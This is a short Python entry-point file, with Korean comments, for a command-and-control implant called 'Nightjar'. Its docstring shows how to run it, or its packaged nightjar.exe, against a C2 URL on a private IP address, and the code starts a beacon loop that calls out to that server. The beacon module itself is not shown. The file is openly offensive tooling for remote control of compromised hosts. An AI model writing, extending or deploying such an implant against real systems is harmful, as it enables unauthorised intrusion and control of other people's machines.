"""Nightjar 임플란트 — 진입점.

사용:
  python3 main.py --c2-url http://192.168.1.10:8443
  python3 main.py --c2-url https://192.168.1.10:8443
  nightjar.exe --c2-url http://192.168.1.10:8443
"""
import argparse
import sys
import os

# PyInstaller -F 모드에서 모듈 경로 설정
if getattr(sys, "frozen", False):
    sys.path.insert(0, os.path.dirname(sys.executable))


def main():
    ap = argparse.ArgumentParser(description="Nightjar Implant")
    ap.add_argument("--c2-url", required=True,
                    help="C2 URL (http://host:port 또는 https://host:port)")
    ap.add_argument("--agent-id", default="", help="에이전트 ID (없으면 UUID)")
    args = ap.parse_args()

    from beacon import Beacon
    beacon = Beacon(c2_url=args.c2_url, agent_id=args.agent_id)
    print(f"[*] Nightjar implant → {args.c2_url}")
    beacon.run()


if __name__ == "__main__":
    main()
